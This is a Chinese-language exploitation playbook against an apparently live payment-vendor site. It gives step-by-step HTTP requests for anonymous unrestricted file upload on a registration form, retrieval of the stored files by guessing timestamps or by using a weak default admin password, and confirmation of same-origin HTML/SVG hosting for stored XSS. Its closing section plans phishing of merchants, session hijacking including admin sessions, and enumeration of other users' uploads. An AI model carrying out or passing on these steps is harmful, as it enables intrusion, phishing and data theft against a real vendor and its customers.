# fenrunbao 报单表单 register.aspx 匿名上传无扩展名白名单 → 非脚本后缀任意落盘 /upload/news/ 并同源回读

## 适用面
- 任何允许匿名提交 multipart 上传的 ASP.NET WebForms 报单/注册/进件表单；
- 服务端用「自生成文件名 + 原样保留扩展名」落盘，且扩展名白名单校验缺失或被注释（本例 register.aspx.cs:219 `//if (!flag)`）。

## 已验证入口与环境
- 入口：`https://wdsdm.fenrunbao.cn/register.aspx?jg=JG000010`（公开报单页，无需登录，`?jg=` 为代理机构参数）
- 落盘目录：`/upload/news/`，匿名可读；落盘命名规则：`A|B|C_<yyyyMMddHHmmss>.<原扩展名>`（A/B/C 对应 PictureFile1/2/3，时间戳为服务端落盘时刻，扩展名原样保留）
- 同族信息泄露面（脚本后缀被拒时的 500 YSOD）见同库条目 `aspnet-customerrors-off-upload-ysod-path-source-leak`

## 前置条件
1. 报单页匿名可 GET，表单 `enctype=multipart/form-data` 且含 `__VIEWSTATE` 等隐藏域；
2. 服务端对上传扩展名不做白名单校验（或校验被注释）；
3. 落盘目录（/upload/news/）允许匿名 HTTP 回读，且静态处理器按扩展名回 Content-Type（.html→text/html、.svg→image/svg+xml）。

## 复现步骤

### 1) GET 页面，提取隐藏域与字段名
```
GET /register.aspx?jg=JG000010 HTTP/1.1
Host: wdsdm.fenrunbao.cn
User-Agent: Mozilla/5.0
Connection: close
```
从 200 HTML 提取：`__VIEWSTATE`（如有 `__EVENTVALIDATION` 一并提）、业务隐藏域 `dailishang=JG000010`、文件域字段名（本例 PictureFile1/2/3）与全部必填文本域。

### 2) POST 完整 multipart，主文件域放 .html
```
POST /register.aspx?jg=JG000010 HTTP/1.1
Host: wdsdm.fenrunbao.cn
Content-Type: multipart/form-data; boundary=----X
```
body：
- 回填第 1 步全部隐藏域原值（`__VIEWSTATE` 必带，否则按钮事件不触发）；
- `dailishang=JG000010`；
- 必填业务域照常填写（shname=probe+随机串、mobile=138xxxxxxxx、email=x@example.com 等）；
- `PictureFile1 = probe_xxxxxx.html`（Content-Type: text/html，正文 `<html><body>UNIQUE_MARKER</body></html>`）；
- `PictureFile2/3 = 合法 jpg`（避免其余文件域先报错）。

成功判据：HTTP 200，body 为 `javascript:window.alert('提交成功，请耐心等待工作人员审核。');window.location.href='register_info.aspx?jg=JG000010';`

### 3) 取真实落盘 URL（需代理商后台会话；后台口令为公开默认弱口令，见同库 id=561 条目）
```
GET /MyShangHuAdd.aspx?id=<新进件UUID> HTTP/1.1
Host: wdsd.fenrunbao.cn
Cookie: .ASPXAUTH=<后台会话>
```
响应内：`<input name="images1" type="hidden" value="http://wdsdm.fenrunbao.cn/upload/news/A_20261104052356.html" />`

无会话时的替代：命名规则 `A_<落盘时刻时间戳>.<ext>` 可在 POST 前后 ±数十秒窗口内盲猜时间戳直接 GET。

### 4) 匿名回读验证同源托管
```
GET /upload/news/A_20261104052356.html HTTP/1.1
Host: wdsdm.fenrunbao.cn
Connection: close
```
```
HTTP/1.1 200 OK
Content-Type: text/html
Content-Length: 39

<html><body>UNIQUE_MARKER</body></html>
```
`.svg` 同法落盘后回读 `200 image/svg+xml`。

## 判据（什么算命中）
- 第 2 步返回「提交成功」而非业务校验错误 → 应用层未拦截该扩展名；
- 第 4 步匿名 GET 200 且正文与上传一致、Content-Type 为 text/html（或 .svg→image/svg+xml）→ 同源 HTML/SVG 托管成立；
- 正文放 `<script>…</script>` 即成同源存储型 XSS 载体（浏览器同源策略下可打该域下的会话）。

## 阴性边界（别再走的路）
- 脚本后缀 `.aspx` / `.AsPx` / `.jpg.aspx` / `.asp` / `.ashx` / `.asmx` 同样无应用层校验，但被主机防护在**文件系统层按扩展名拒绝**：POST 后 500 `System.UnauthorizedAccessException`「对路径 …upload\news\A_….aspx 的访问被拒绝」；
- 纯 ASCII 内容的 .aspx 亦被拒 → 排除内容识别，是扩展名维度的主机层防护；
- 结论：**上传→RCE 判死**，价值收敛在「厂商主域同源 HTML/SVG 托管」（钓鱼页、存储型 XSS 载体、品牌滥用）。

## 失败时的常见原因
- `__VIEWSTATE` 未回填或过期 → 按钮事件不触发或 ViewState MAC 异常；现场 GET 后立即 POST；
- 必填业务域缺失 → 服务端在业务校验阶段 return，没走到 SaveAs；
- 走了本机代理/平台代理 → 该站对代理 TLS 握手可能失败或 Host 被改写；用 requests `trust_env=False` 或 curl `--noproxy '*'` 直连；
- 第 4 步 404 → 时间戳猜偏：落盘时刻是服务端时间，按 POST 返回前后扩窗重试，或走第 3 步后台确认；
- Content-Type 与预期不符 → 个别前置 CDN 会改写响应头，以正文回读一致为准。

## 情报价值与下一步
- 在支付厂商主域上存放任意 HTML：可直接构造面向其商户/代理的钓鱼页，或托管同源 XSS 打该域下任意会话（含后台）；
- 落盘命名规则已知 → 可批量枚举他人上传文件（时间戳爆破 + 目录遍历无禁忌时）；
- 与弱口令后台条目组合：后台可见进件附件列表 → 落盘 URL 确定性获取，无需盲猜时间戳。